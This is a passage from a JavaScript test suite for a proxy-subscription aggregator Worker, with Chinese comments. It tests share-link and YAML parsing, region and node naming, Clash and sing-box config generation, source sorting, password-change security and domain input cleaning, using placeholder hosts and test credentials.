  ok(cls('尼日利亚') === '尼日利亚' && cls('尼日尔') === '尼日尔', '尼日利亚与尼日尔分得开')

  // 两字母代码不加词边界会闯祸：ID 命中 Madrid、TH 命中 North
  ok(cls('Madrid Node') !== '印尼', 'Madrid 不被 ID 误判为印尼')
  ok(cls('North Node') !== '泰国', 'North 不被 TH 误判为泰国')
  ok(cls('My Node 01') !== '马来西亚', 'My 不被 MY 误判为马来西亚')
  ok(T.REGIONS.find(r => r.key === 'jp').re.source.includes('\\bJP\\b'), '两字母代码带词边界')

  // 繁体、简称、官方长名都要认
  ok(cls('🇦🇹 奧地利') === '奥地利', '繁体「奧地利」')
  ok(cls('中国澳门特别行政区') === '澳门', '官方长名剥出简称')
  ok(cls('澳門 家宽') === '澳门', '繁体澳門')
  ok(cls('澳洲 悉尼') === '澳大利亚', '澳洲=澳大利亚，且不与澳门混淆')

  // 兜底仍在：认不出的不能报错
  ok(cls('完全无法识别的节点') === '其他', '认不出时仍落到「其他」')

  // 快照存的是抓取当时算好的 region。地区表一改，老快照必须重算，
  // 否则 403 的源永远靠快照供节点，新规则对它就是不生效。
  const wsrc3 = fs.readFileSync(require('path').join(__dirname,'..','worker.js'), 'utf8')
  ok(/s\.nodes\.map\(n => \(\{ \.\.\.n, region: regionOf\(n\.raw\) \}\)\)/.test(wsrc3),
     '读快照时重算地区，不沿用旧分类')
  ok(wsrc3.includes('function regionOf'), '地区判定收敛到单一入口')
  ok((wsrc3.match(/REGIONS\.find\(x => x\.re\.test/g) || []).length === 1,
     '没有第二处各写各的地区判定')
}

sec('26. 入站格式：分享链接 / 块式 YAML')
{
  // 机场按 UA 给什么格式全凭它高兴。只认一种的后果是「换个 UA 重试」
  // 和「粘贴导入」这两条退路一起失效 —— 链接被 403 挡住时就彻底没辙了。
  const P = T.parseShareLine
  // 分享链接里取出的字符串值现在一律带 JSON 引号（防 YAML 把 *abc / 0888 当别的类型），比较前先 unquote
  const U = x => T.unquote(x === undefined ? '' : x)

  const vl = P('vless://11111111-2222-3333-4444-555555555555@a.example.invalid:443?type=ws&security=tls&sni=s.example.invalid&fp=chrome&host=h.example.invalid&path=%2Fray#%E6%97%A5%E6%9C%AC01')
  ok(vl && vl.type === 'vless' && U(vl.server) === 'a.example.invalid' && vl.port === '443', 'vless 基本字段')
  ok(vl && vl._name === '日本01', 'fragment urldecode 成节点名')
  ok(vl && vl.network === 'ws' && T.parseFlow(vl['ws-opts']).path === '/ray' && T.parseFlow(vl['ws-opts']).headers.Host === 'h.example.invalid', 'vless ws 传输层')
  ok(vl && U(vl.servername) === 's.example.invalid' && U(vl['client-fingerprint']) === 'chrome', 'sni 映射到 servername')

  const re = P('vless://11111111-2222-3333-4444-555555555555@b.example.invalid:443?security=reality&pbk=-PLACEHOLDERPUBKEY0000&sid=0123456789abcdef&flow=xtls-rprx-vision#R')
  ok(re && U(re.flow) === 'xtls-rprx-vision', 'reality 的 flow')
  ok(re && /public-key: (["'])-PLACEHOLDERPUBKEY0000\1/.test(re['reality-opts']), "以 '-' 开头的 public-key 自动加引号")

  const tj = P('trojan://pwd@[2001:db8::1]:443?sni=s.example.invalid&allowInsecure=1#IPv6')
  ok(tj && U(tj.server) === '2001:db8::1', 'IPv6 方括号已剥离')
  ok(tj && U(tj.sni) === 's.example.invalid' && tj['skip-cert-verify'] === 'true', 'trojan 用 sni 字段名')

  const hy = P('hysteria2://pwd@c.example.invalid:35000/?insecure=1&sni=s.example.invalid&obfs=salamander&obfs-password=op&mport=35000-39000#US')
  ok(hy && hy.type === 'hysteria2' && U(hy.ports) === '35000-39000' && U(hy.obfs) === 'salamander', 'hysteria2 含端口跳跃与 obfs')

  ok(U(P('ss://YWVzLTI1Ni1nY206cGFzc3dvcmQ@d.example.invalid:8388#SS').cipher) === 'aes-256-gcm', 'ss SIP002 格式')
  const ssOld = 'ss://' + Buffer.from('aes-256-gcm:password@e.example.invalid:8388', 'utf8').toString('base64') + '#SSOld'
  ok(P(ssOld) && U(P(ssOld).server) === 'e.example.invalid', 'ss 整串 base64 的老格式')

  const vm = 'vmess://' + Buffer.from(JSON.stringify({v:'2',ps:'VM01',add:'f.example.invalid',port:'443',id:'11111111-2222-3333-4444-555555555555',aid:'0',net:'ws',host:'h.example.invalid',path:'/vm',tls:'tls'}), 'utf8').toString('base64')
  const vmn = P(vm)
  ok(vmn && vmn._name === 'VM01' && vmn.network === 'ws' && vmn.tls === 'true', 'vmess base64 JSON 格式')

  ok(P('http://example.invalid/x') === null && P('随便一行文字') === null, '非分享链接返回 null')

  // 块式 YAML：v2board 系最常见的写法，缩进字段要收成和单行格式一样的形状
  const blockY = [
    'proxies:',
    '  - name: "🇭🇰 香港 01"',
    '    type: vmess',
    '    server: hk.example.invalid',
    '    port: 443',
    '    uuid: 11111111-2222-3333-4444-555555555555',
    '    network: ws',
    '    ws-opts:',
    '      path: /ray',
    '      headers:',
    '        Host: hk.example.invalid',
    '  - name: "剩余流量：500.5 GB"',
    '    type: trojan',
    '    server: 127.0.0.1',
    '    port: 1',
    '    password: x',
    'rules:',
    '  - DOMAIN-SUFFIX,example.invalid,DIRECT',
  ].join('\n')
  const bf = T.splitFeed(blockY)
  ok(bf.nodes.length === 1, '块式 YAML 解析出节点')
  ok(bf.notes.length === 1 && bf.notes[0].includes('500.5'), '块式里的公告条目照样识别')
  ok(/path: \/ray/.test(bf.nodes[0]['ws-opts']) && /Host: hk\.example\.invalid/.test(bf.nodes[0]['ws-opts']), '多层缩进收成 flow 字符串')

  // 同一份订阅的两种表达必须解析出同一批节点，否则换 UA 重试就成了开盲盒
  const asShare = [
    'vless://11111111-2222-3333-4444-555555555555@a.example.invalid:443?type=ws&security=tls&host=h.example.invalid&path=%2Fray#JP01',
    'hysteria2://pwd@c.example.invalid:35000/?sni=s.example.invalid#US01',
  ].join('\n')
  const asYaml = [
    'proxies:',
    "  - {name: JP01, type: vless, server: a.example.invalid, port: 443, tls: true, network: ws, ws-opts: { path: /ray, headers: { Host: h.example.invalid } }}",
    '  - {name: US01, type: hysteria2, server: c.example.invalid, port: 35000, password: pwd, sni: s.example.invalid}',
  ].join('\n')
  const s1 = T.splitFeed(asShare), s2 = T.splitFeed(asYaml)
  ok(s1.nodes.length === s2.nodes.length && s1.nodes.length === 2, '两种格式节点数一致')
  ok(s1.nodes.map(n => n._name).join() === s2.nodes.map(n => n._name).join(), '两种格式节点名一致')
  ok(s1.nodes[0].network === s2.nodes[0].network && JSON.stringify(T.parseFlow(s1.nodes[0]['ws-opts'])) === JSON.stringify(T.parseFlow(s2.nodes[0]['ws-opts'])), '两种格式传输层一致')

  // base64 包裹的分享链接：浏览器直接打开订阅链接看到的就是这个
  const wrapped = Buffer.from(asShare, 'utf8').toString('base64')
  ok(T.splitFeed(T.b64decode(wrapped)).nodes.length === 2, 'base64 包裹的分享链接列表')

  // flow 字符串的正反变换必须闭环，否则 sing-box / 分享链接导出会读空
  const fl = T.nestFlow({ path: '/x', headers: { Host: 'h.example.invalid' }, empty: '' })
  ok(fl === '{ path: /x, headers: { Host: h.example.invalid } }', 'nestFlow 跳过空值')
  const back = T.parseFlow(fl)
  ok(back.path === '/x' && back.headers.Host === 'h.example.invalid', 'parseFlow 还原嵌套')
  ok(T.parseFlow(T.nestFlow({ k: '-dash' })).k === '-dash', "带引号的值能原样还原")
}

sec('27. rules 段不再全量扫描（免费版 CPU 预算）')
{
  // 完整 Clash 配置里 rules 能有上万行，既没有节点也没有公告。
  // 免费版单次请求只有 10ms CPU，白扫这一段就能把预算耗光。
  const head = ['proxies:', "  - {name: JP01, type: ss, server: a.example.invalid, port: 443, cipher: aes-128-gcm, password: x}"]
  const rules = ['rules:', ...Array.from({ length: 20000 }, (_, i) => `  - DOMAIN-SUFFIX,d${i}.example.invalid,DIRECT`)]
  const big = [...head, ...rules].join('\n')
  const r = T.splitFeed(big)
  ok(r.nodes.length === 1, '大 rules 段不影响节点解析')

  // rules 段里的行也是 `- xxx` 列表项，长得像节点，一条都不该被收进来
  const trap = [...head, ...rules.slice(0, 50),
    '  - {name: TRAP, type: ss, server: b.example.invalid, port: 443, cipher: aes-128-gcm, password: x}'].join('\n')
  const tr = T.splitFeed(trap)
  ok(tr.nodes.length === 1 && tr.nodes[0]._name === 'JP01', 'rules 段里的行不被当成节点')

  // 这条才是 break 的守卫。没有 break 的话，rules 每一行仍要过一遍 JUNK
  // 正则 —— CPU 就是这么烧掉的。藏在 rules 之后的公告若能被读到，
  // 就说明还在往下扫。用行为断言而不是计时：计时会随机器负载误报，
  // 别把「性能有没有回归」赌在跑测试那一刻的负载上。
  ok(T.splitFeed([...head, ...rules.slice(0, 50), '# 剩余流量：100 GB'].join('\n')).notes.length === 0,
     '扫到 rules 即停止，之后的内容一概不看')
  const timeIt = t => { for (let i = 0; i < 3; i++) T.splitFeed(t); const s = process.hrtime.bigint(); for (let i = 0; i < 5; i++) T.splitFeed(t); return Number(process.hrtime.bigint() - s) / 5e6 }
  console.log(`  ℹ️  参考耗时：无 rules ${timeIt(head.join('\n')).toFixed(2)}ms · 两万行 rules ${timeIt(big).toFixed(2)}ms`)

  // 公告若写在 rules 之后就读不到了 —— 机场都写在头部，这是可接受的取舍，
  // 但 proxies 段里的公告条目必须照常识别
  const withNote = ['# 剩余流量：100 GB', ...head, ...rules.slice(0, 5)].join('\n')
  ok(T.splitFeed(withNote).notes.length === 1, 'rules 之前的公告仍然采集')
}

sec('28. 拉不通时的退路：粘贴导入')
{
  const u = { id: 'test01', name: '测试机场' }
  const feed = [
    'vless://11111111-2222-3333-4444-555555555555@a.example.invalid:443?type=ws&security=tls&path=%2Fray#%F0%9F%87%AF%F0%9F%87%B5JP01',
    'hysteria2://pwd@c.example.invalid:35000/?sni=s.example.invalid#%F0%9F%87%BA%F0%9F%87%B8US01',
    'trojan://pwd@d.example.invalid:443?sni=s.example.invalid#%E5%89%A9%E4%BD%99%E6%B5%81%E9%87%8F%EF%BC%9A500.5%20GB',
  ].join('\n')
  const r = T.parsePasted(feed, u)
  ok(!r.err && r.got.nodes.length === 2, '粘贴分享链接列表可解析')
  ok(r.got.nodes[0].up === 'test01' && r.got.nodes[0].region === 'jp', '节点带上来源与地区')
  ok(r.got.info && r.got.info.total === Math.round(500.5 * 1073741824), '公告藏在 fragment 里也能出用量')

  ok(T.parsePasted(Buffer.from(feed, 'utf8').toString('base64'), u).got.nodes.length === 2, '粘贴 base64 整份订阅')

  // 复制错东西是常事，得说清楚而不是静默收下一个空源
  ok(!!T.parsePasted('', u).err, '空内容被拒')
  ok(!!T.parsePasted('   \n  ', u).err, '纯空白被拒')
  ok(!!T.parsePasted('<html><body>Just a moment...</body></html>', u).err, '误粘网页被拒')
  ok(T.parsePasted('乱码乱码', u).err.includes('订阅内容本身'), '拒绝时提示该复制什么')

  // 逐个 UA 试完还是不行，错误得说清楚卡在哪儿
  ok(T.triesMsg([{ ua: 'a', status: 403, body: 'Sorry, you have been blocked' }, { ua: 'b', status: 403 }])
     === 'HTTP 403（Sorry, you have been blocked）', '403 带上拦截页正文')
  ok(T.triesMsg([{ ua: 'a', status: 200, n: 0 }, { ua: 'b', status: 200, n: 0 }]).includes('都能访问，但都没解析出节点'),
     '能访问但解析不出，措辞要和拉不通区分开')
  ok(T.triesMsg([{ ua: 'a', status: 403 }, { ua: 'b', err: 'connection lost' }]) === 'HTTP 403；connection lost', '多种失败合并去重')

  // 粘贴导入的源没有链接可拉，别去 fetch 空串
  ok(T.feedFormat('proxies:\n  - {}', 'proxies:\n  - {}') === 'Clash YAML', '格式识别：Clash')
  const oneLink = 'vless://11111111-2222-3333-4444-555555555555@a.example.invalid:443#X'
  ok(T.feedFormat(Buffer.from(oneLink, 'utf8').toString('base64'), oneLink) === 'base64 分享链接', '格式识别：base64')
  ok(T.feedFormat(oneLink, oneLink) === '明文分享链接', '格式识别：明文分享链接')

  const ui = T.adminHTML(true, true)
  ok(/canPaste/.test(ui), '拉取失败时提供粘贴入口')
  ok(ui.includes('全选复制'), '告诉用户具体该怎么做')
  ok(/act:'add', name, url, text/.test(ui) || /act:'add', name, url, text:t2/.test(ui), '添加时把粘贴内容一起提交')
  // 服务端返回非 JSON（CPU 超限的 1102 页、网关错误）时不能静默失败
  ok(/JSON\.parse\(raw\)/.test(ui) && /非 JSON 响应/.test(ui), 'api() 兜住非 JSON 响应')
}

sec('29. sing-box：不支持的协议不得留下悬空引用')
{
  // 以前 toSB 认不出的协议被 filter 掉，地区组却仍按全量节点取名字，
  // 于是引用一堆不存在的 tag —— sing-box 是拒绝加载整份配置，不是跳过那几个。
  const mk = (name, region, kv) => ({ up: 'x', upName: 'A', region, raw: name, name, key: 'x::' + name, kv })
  const weird = [
    mk('🇯🇵 日本 01', 'jp', { type: 'ss', server: 'a.example.invalid', port: '443', cipher: 'aes-128-gcm', password: 'x' }),
    mk('🇯🇵 日本 02', 'jp', { type: 'wireguard', server: 'b.example.invalid', port: '443' }),   // toSB 认不出
    mk('🇭🇰 香港 01', 'hk', { type: '未来协议', server: 'c.example.invalid', port: '443' }),     // 同上
  ]
  ok(T.toSB(weird[1]) === null && T.toSB(weird[2]) === null, '认不出的协议返回 null')
  const sb = JSON.parse(T.genSB(weird, P, LIB, OWN, SET))
  const tags = new Set(sb.outbounds.map(o => o.tag))
  const miss = []
  sb.outbounds.forEach(o => (o.outbounds || []).forEach(x => { if (!tags.has(x)) miss.push(`${o.tag}→${x}`) }))
  sb.route.rules.forEach(r => { if (r.outbound && !tags.has(r.outbound)) miss.push('rule→' + r.outbound) })
  ok(miss.length === 0, '认不出的节点连同分组引用一起剔除' + (miss.length ? ': ' + miss.slice(0, 3) : ''))
  ok(!tags.has('🇭🇰 香港 01'), '整个香港组消失，而不是留一个空组')
  ok(tags.has('🇯🇵 日本'), '仍有可用节点的地区组保留')

  // fixture 里的 vless 上游节点必须真的转出 outbound。
  // 自有节点也是 vless+reality，按 tag 排除掉，否则断言会命中它而不是上游节点。
  const sd = JSON.parse(T.genSB(up, P, LIB, OWN, SET))
  const ownTags = new Set(Object.values(OWN).map(n => n.name))
  const upVless = sd.outbounds.filter(o => o.type === 'vless' && !ownTags.has(o.tag))
  ok(upVless.length === 2, `上游 vless 转出 outbound（${upVless.length}）`)
  const wsOut = upVless.find(o => o.transport && o.transport.type === 'ws')
  ok(wsOut && wsOut.transport.path === '/ray' && wsOut.transport.headers.Host === 'example.invalid', '上游 vless+ws 转出 transport')
  ok(wsOut && wsOut.tls && wsOut.tls.server_name === 'example.invalid', 'servername 映射到 tls.server_name')
  const reOut = upVless.find(o => o.tls && o.tls.reality)
  ok(reOut && reOut.tls.reality.public_key === '-PLACEHOLDERPUBKEY0000000000000000000000000', 'reality-opts 转出 public_key')
  ok(reOut && reOut.tls.reality.short_id === '0123456789abcdef', 'reality-opts 转出 short_id')
  ok(reOut && reOut.flow === 'xtls-rprx-vision', 'vision flow 带过去')
  const vmOut = sd.outbounds.find(o => o.type === 'vmess')
  ok(vmOut && vmOut.tls && vmOut.tls.enabled && vmOut.transport && vmOut.transport.type === 'ws', 'vmess 带上 tls 与 ws transport')
}

sec('30. 节点命名带上来源机场')
{
  // 下发到客户端的名字里看不出节点是哪家机场的，出问题时没法判断该找谁。
  const kv = { type: 'ss', server: 'a.example.invalid', port: '443', cipher: 'aes-128-gcm', password: 'x' }
  const mk = (up, upName, raw) => ({ up, upName, raw, region: T.regionOf(raw), kv })
  const three = [
    mk('a', '三毛机场', '日本1|移动优化'), mk('a', '三毛机场', '2x专线-日本-2'), mk('a', '三毛机场', '香港原生IP-1'),
    mk('b', 'MESL', '🇯🇵 日本 01'), mk('b', 'MESL', '🇯🇵 日本 02'),
    mk('c', '赔钱机场', '🇺🇸美国01-0.1倍'),
  ]
  const named = T.applyNaming(three, {})
  ok(named[0].name === '🇯🇵 日本 01 · 三毛机场', `格式为「地区 序号 · 机场」（实际 ${named[0].name}）`)
  ok(named[5].name === '🇺🇸 美国 01 · 赔钱机场', '不同地区各自编号')

  // 每家从 01 起：一眼看得出某家在某地区有几个节点，加删源也不牵动别家编号
  ok(named[1].name === '🇯🇵 日本 02 · 三毛机场' && named[3].name === '🇯🇵 日本 01 · MESL',
     '序号按「机场 + 地区」各排各的，不是全地区连号')
  ok(named[2].name === '🇭🇰 香港 01 · 三毛机场', '同一机场换地区后重新起号')

  // 两个源起同名会让 Clash 只认其中一个 proxy
  const dup = T.applyNaming([mk('x', '未命名机场', '日本-1'), mk('y', '未命名机场', '日本-1')], {})
  ok(dup[0].name === '🇯🇵 日本 01 · 未命名机场 1' && dup[1].name === '🇯🇵 日本 01 · 未命名机场 2',
     '重名机场补序号区分')
  ok(new Set(dup.map(n => n.name)).size === dup.length, '重名机场下节点名仍唯一')

  // 自定义重命名按 up::raw 存，不受命名规则变动影响
  const ov = T.applyNaming(three, { 'a::日本1|移动优化': { name: '我的日本节点' } })
  ok(ov[0].name === '我的日本节点' && ov[0].custom === true, '自定义重命名优先于自动命名')
  ok(ov[0].auto === '🇯🇵 日本 01 · 三毛机场', '自动名仍保留在 auto 字段里供还原')

  // 地区组名绝不能带机场名 —— 分流策略指向的就是它，带了就等于每次加源都改策略目标
  const up3 = named.filter(n => !n.off)
  const cy = T.genClash(false, up3, P, LIB, {}, SET)
  const cd = yaml ? yaml.load(cy) : null
  if (cd) {
    const rg = cd['proxy-groups'].filter(g => g.type === 'url-test').map(g => g.name)
    ok(rg.includes('🇯🇵 日本') && !rg.some(n => /三毛|MESL|赔钱/.test(n)), '地区组名不含机场名')
    const pn = new Set(cd.proxies.map(p => p.name))
    ok(pn.size === cd.proxies.length, '多机场下 proxies 名唯一')
    const dang = []
    const gn = new Set(cd['proxy-groups'].map(g => g.name))
    cd['proxy-groups'].forEach(g => (g.proxies || []).forEach(x => {
      if (!pn.has(x) && !gn.has(x) && !['DIRECT', 'REJECT'].includes(x)) dang.push(`${g.name}→${x}`)
    }))
    ok(dang.length === 0, '改名后分组引用无悬空' + (dang.length ? ': ' + dang.slice(0, 2) : ''))
  }
  const sb3 = JSON.parse(T.genSB(up3, P, LIB, {}, SET))
  const t3 = new Set(sb3.outbounds.map(o => o.tag)), m3 = []
  sb3.outbounds.forEach(o => (o.outbounds || []).forEach(x => { if (!t3.has(x)) m3.push(`${o.tag}→${x}`) }))
  ok(m3.length === 0, '改名后 sing-box 引用无悬空' + (m3.length ? ': ' + m3.slice(0, 2) : ''))

  // 名字里已经有机场了，管理端右侧那列再显示一遍就是重复
  const ui = T.adminHTML(true, true)
  ok(!/<span class="raw">\$\{esc\(n\.upName\)\} · \$\{esc\(n\.raw\)\}<\/span>/.test(ui), '节点行不再重复显示机场名')
}

sec('31. 订阅源可拖拽排序')
{
  const ui = T.adminHTML(true, true)
  // 拖拽逻辑与策略列表共用一份实现：各写一套的话，一边修了抖动另一边照旧
  ok(/function bindDrag\(listSel, itemSel, persist\)/.test(ui), 'bindDrag 已泛化为可复用')
  ok(/bindDrag\('#pollist', '\.pol', persistOrder\)/.test(ui), '策略列表沿用同一实现')
  ok(/bindDrag\('\.uplist\.src', '\.up', persistUpOrder\)/.test(ui), '订阅源列表绑定拖拽')
  ok(!/function bindDrag\(\)\{/.test(ui) && !/getElementById\('pollist'\)\n\s+if \(!list\) return\n\s+let src/.test(ui),
     '没有残留的写死版本')

  ok(/<span class="grip" data-tip="拖动调整顺序">/.test(ui), '订阅源行有拖拽手柄')
  ok(/async function persistUpOrder/.test(ui), '存在顺序落库函数')
  ok(/act:'sort', ids/.test(ui), '按 id 列表提交顺序')
  ok(/靠上的机场，节点排在订阅前面/.test(ui), '说明顺序的实际作用')
  // 一个源时排不了序，提示只会碍眼
  ok(/ST\.upstreams\.length > 1[\s\S]{0,120}拖动左侧手柄/.test(ui), '只有多个源时才显示排序提示')

  // 拖完立刻重建 DOM 会把用户刚拖好的行又抹一遍，只同步索引即可
  ok(/\[\.\.\.list\.querySelectorAll\('\.up'\)\]\.forEach\(\(el, i\) => \{ el\.dataset\.i = i \}\)/.test(ui),
     '保存后只回填索引，不重建订阅源行')
  // 但增删源确实重建了行，那里必须重新绑定
  ok(/list\.innerHTML = ST\.upstreams\.map\(upRow\)[\s\S]{0,120}bindDrag\('\.uplist\.src'/.test(ui),
     '增删源重建行后重新绑定拖拽')
  ok(/upRow\(nu, ST\.upstreams\.length - 1\)/.test(ui), '增量插入的行带上正确索引')

  // 排序不改变任何节点内容，作废缓存等于让用户干等一轮全量重拉
  const src = fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8')
  ok(/body\.act === 'sort'[\s\S]{0,400}c\.nodes\.sort/.test(src), '排序只重排缓存，不作废')
  ok(/else \{\s*\n\s*await CONF\.delete\('cache:nodes'\)/.test(src), '其它操作仍然作废缓存')
  ok(/for \(const u of ups\) if \(!seen\.has\(u\.id\)\) next\.push\(u\)/.test(src), '不在 ids 里的源不会被丢掉')
  ok(/next\.length !== ups\.length[\s\S]{0,60}顺序数据不完整/.test(src), '数量对不上就拒绝落库')
}

sec('32. 排序接口的行为契约（真调 apiRoute）')
{
  // 顺序落库这件事有一堆边界：并发下 ids 不全、重复 id、幽灵 id。
  // 这些靠扫源码是守不住的，得真发请求。
  const exp = String(Date.now() + 3600e3)
  const cookie = 'sess=' + encodeURIComponent(exp + '.' + await T.hmac(await T.sessionSecret(), exp))
  const call = async body => {
    const req = new Request('https://x/api/upstreams', {
      method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: cookie }, body: JSON.stringify(body),
    })
    const r = await T.apiRoute(req, new URL('https://x/api/upstreams'), null)
    return { status: r.status, body: await r.json() }
  }
  const setUps = a => { KV['upstreams'] = JSON.stringify(a) }
  const ids = () => JSON.parse(KV['upstreams']).map(u => u.id).join(',')

  setUps([{ id: 'a', name: '三毛机场' }, { id: 'b', name: 'MESL' }, { id: 'c', name: '赔钱机场' }])
  KV['cache:nodes'] = JSON.stringify({ at: 1, nodes: [
    { up: 'a', raw: '三毛-日1' }, { up: 'a', raw: '三毛-日2' }, { up: 'b', raw: 'MESL-日1' },
    { up: 'c', raw: '赔钱-日1' }, { up: 'c', raw: '赔钱-日2' }] })
  let r = await call({ act: 'sort', ids: ['c', 'a', 'b'] })
  ok(r.body.ok && ids() === 'c,a,b', `排序落库（${ids()}）`)
  const cn = JSON.parse(KV['cache:nodes']).nodes.map(n => n.raw)
  ok(cn.join() === '赔钱-日1,赔钱-日2,三毛-日1,三毛-日2,MESL-日1', '缓存节点跟着重排：' + cn.join(' | '))
  ok(cn[0] === '赔钱-日1' && cn[1] === '赔钱-日2', '同机场内相对顺序不变（排序必须稳定）')
  ok(KV['cache:nodes'] !== undefined, '排序不作废缓存，不让用户干等全量重拉')

  // 另一个标签页刚加了源，这边提交的 ids 里没有它
  setUps([{ id: 'a', name: 'A' }, { id: 'b', name: 'B' }, { id: 'n', name: '新加的' }])
  r = await call({ act: 'sort', ids: ['b', 'a'] })
  ok(r.body.ok && ids() === 'b,a,n', `ids 不全时漏掉的源追加到末尾，不丢（${ids()}）`)

  setUps([{ id: 'a', name: 'A' }, { id: 'b', name: 'B' }])
  r = await call({ act: 'sort', ids: ['b', 'b', 'ghost', 'a'] })
  ok(r.body.ok && ids() === 'b,a', `重复 id 与不存在的 id 被忽略（${ids()}）`)

  setUps([{ id: 'a', name: 'A' }, { id: 'b', name: 'B' }])
  r = await call({ act: 'sort', ids: [] })
  ok(r.body.ok && ids() === 'a,b', '空 ids 保持原序')
  r = await call({ act: 'sort', ids: '不是数组' })
  ok(r.body.ok && ids() === 'a,b', '非数组入参不炸')

  // 对照：改动内容的操作仍然要作废缓存
  KV['cache:nodes'] = JSON.stringify({ at: 1, nodes: [] })
  await call({ act: 'toggle', id: 'a' })
  ok(KV['cache:nodes'] === undefined, '停用/启用仍然作废缓存')

  // 顺带守一下鉴权：没 cookie 一律 401
  const anon = await T.apiRoute(
    new Request('https://x/api/upstreams', { method: 'POST', body: '{"act":"sort","ids":[]}' }),
    new URL('https://x/api/upstreams'), null)
  ok(anon.status === 401, '未登录访问排序接口返回 401')
}

sec('33. 修改密码')
{
  // 以前只有首次初始化那一次机会设密码，之后想换只能去 KV 删 auth:password，
  // 而那会让公网上的管理端一直裸奔到重设为止。
  const sha = async s => T.sha256(s)
  const login = async () => {
    const exp = String(Date.now() + 3600e3)
    return 'sess=' + encodeURIComponent(exp + '.' + await T.hmac(await T.sessionSecret(), exp))
  }
  const call = async (body, cookie) => {
    const h = { 'Content-Type': 'application/json' }
    if (cookie) h.Cookie = cookie
    const req = new Request('https://x/api/password', { method: 'POST', headers: h, body: JSON.stringify(body) })
    const r = await T.apiRoute(req, new URL('https://x/api/password'), null)
    return { status: r.status, body: await r.json(), setCookie: r.headers.get('Set-Cookie') }
  }

  KV['auth:password'] = JSON.stringify(await sha('oldpass123'))
  let cookie = await login()

  let r = await call({ oldPassword: '错的密码', newPassword: 'newpass123' }, cookie)
  ok(r.status === 401 && /当前密码不正确/.test(r.body.msg), '旧密码不对则拒绝')
  ok(JSON.parse(KV['auth:password']) === await sha('oldpass123'), '拒绝时密码未被改动')

  r = await call({ oldPassword: 'oldpass123', newPassword: 'short' }, cookie)
  ok(r.status === 400 && /至少 8 位/.test(r.body.msg), '新密码太短则拒绝')

  r = await call({ oldPassword: 'oldpass123', newPassword: 'oldpass123' }, cookie)
  ok(r.status === 400 && /相同/.test(r.body.msg), '新旧密码相同则拒绝')

  // 光有 cookie 不够 —— cookie 被借走时，改密码等于把号让出去
  r = await call({ newPassword: 'newpass123' }, cookie)
  ok(r.status === 401, '不带当前密码、只凭登录态改不了')

  r = await call({ oldPassword: 'oldpass123', newPassword: 'newpass123' }, cookie)
  ok(r.body.ok === true, '旧密码正确则允许修改')
  ok((await T.verifyPassword('newpass123', JSON.parse(KV['auth:password']))).ok, '新密码已落库（存的是哈希）')
  ok(/^pbkdf2\$/.test(JSON.parse(KV['auth:password'])), '新密码用加盐的 PBKDF2 存储')
  ok(JSON.parse(KV['auth:password']) !== 'newpass123', '绝不存明文')

  // 换了密码，别处的会话就该作废，否则改了等于没改
  const stale = await T.apiRoute(
    new Request('https://x/api/state', { headers: { Cookie: cookie } }), new URL('https://x/api/state'), null)
  ok(stale.status === 401, '旧 cookie 已失效，其它设备被登出')
  ok(/^sess=/.test(r.setCookie || ''), '当前设备换发新 cookie，不被自己踢下线')
  const fresh = r.setCookie.match(/^sess=([^;]+)/)[1]
  const ok2 = await T.apiRoute(
    new Request('https://x/api/state', { headers: { Cookie: 'sess=' + fresh } }), new URL('https://x/api/state'), null)
  ok(ok2.status !== 401, '新发的 cookie 可继续访问')

  // 未登录当然改不了
  const anon = await call({ oldPassword: 'newpass123', newPassword: 'another123' }, null)
  ok(anon.status === 401, '未登录访问改密码接口返回 401')

  const ui = T.adminHTML(true, true)
  ok(/onclick="changePwd\(\)"/.test(ui), '管理端有修改密码入口')
  ok(/type="password"/.test(ui), '密码框用 type=password，不明文回显')
  ok(/两次输入的新密码不一致/.test(ui), '要求输两遍，输错了不至于下次登录才发现')
  ok(!/value="\$\{esc\(.*password.*\)\}"/i.test(ui), '页面不回填任何密码值')
  delete KV['auth:password']
}

sec('34. 直连域名的输入清洗')
{
  const exp = String(Date.now() + 3600e3)
  const cookie = 'sess=' + encodeURIComponent(exp + '.' + await T.hmac(await T.sessionSecret(), exp))
  const save = async directDomains => {
    const req = new Request('https://x/api/settings', {
      method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: cookie },
      body: JSON.stringify({ domain: '', directDomains, directIPs: [] }),
    })
    const r = await T.apiRoute(req, new URL('https://x/api/settings'), null)
    return (await r.json()).settings.directDomains
  }

  // DOMAIN-SUFFIX 本身就含所有子域名，写通配符会生成一条永远匹配不上的规则，
  // 而且是静默失效 —— 不报错，只是不生效，等发现时早绕远路跑半天了
  ok((await save(['*.example.com']))[0] === 'example.com', "剥掉 `*.` 前缀")
  ok((await save(['.example.com']))[0] === 'example.com', '剥掉前导点')
  ok((await save(['https://tokenhub.example.net/v1/responses']))[0] === 'tokenhub.example.net', '完整 URL 剥成域名')
  ok((await save(['http://a.example.com:8443/x?y=1#z']))[0] === 'a.example.com', '端口、查询串、锚点一并剥掉')
  ok((await save(['  Example.COM  ']))[0] === 'example.com', '去空白并转小写')
  ok((await save(['example.com']))[0] === 'example.com', '正常输入原样保留')
  const many = await save(['a.com', '', '  ', 'b.com'])
  ok(many.length === 2 && many.join() === 'a.com,b.com', '空行被丢弃')

  // 清洗后生成的规则必须是能匹配上的那种
  const SET = { ...T.DEFAULT_SETTINGS, domain: '', directDomains: await save(['*.example.com']), directIPs: [] }
  const cy = T.genClash(false, [], P, LIB, T.DEFAULT_NODES, SET)
  ok(/- DOMAIN-SUFFIX,example\.com,DIRECT/.test(cy), '生成的是 DOMAIN-SUFFIX,example.com')
  ok(!/\*/.test(cy.split('\n').filter(l => l.includes('example.com')).join('')), '规则里不含通配符')

  const ui = T.adminHTML(true, true)
  ok(/子域名自动包含/.test(ui), '界面上说明了不用写通配符')
  delete KV['settings']
}

sec('35. 链式代理')
{
  // 一条链 = 先连中转、再从中转连落地，出口 IP 是落地的。
  // 用途：自建做中转（入口线路好），机场家宽做落地（住宅 IP 风控友好）。
  const land = up.find(n => n.kv.type === 'vless' && n.kv.network === 'ws')
  const hy = up.find(n => n.kv.type === 'hysteria2')
  ok(!!land && !!hy, 'fixture 里有可作落地的 vless+ws 与 hysteria2 节点')
  const ownKey = Object.keys(OWN)[0]
  const chains = [{ id: 'c1', name: '🔗 AI 家宽链', via: 'own:' + ownKey, out: land.key, enabled: true }]
  const liveKeys = [...new Set(up.map(n => n.region))]

  // 落地协议决定这条链能不能通：内层跑在外层隧道里，UDP 系协议转发不了
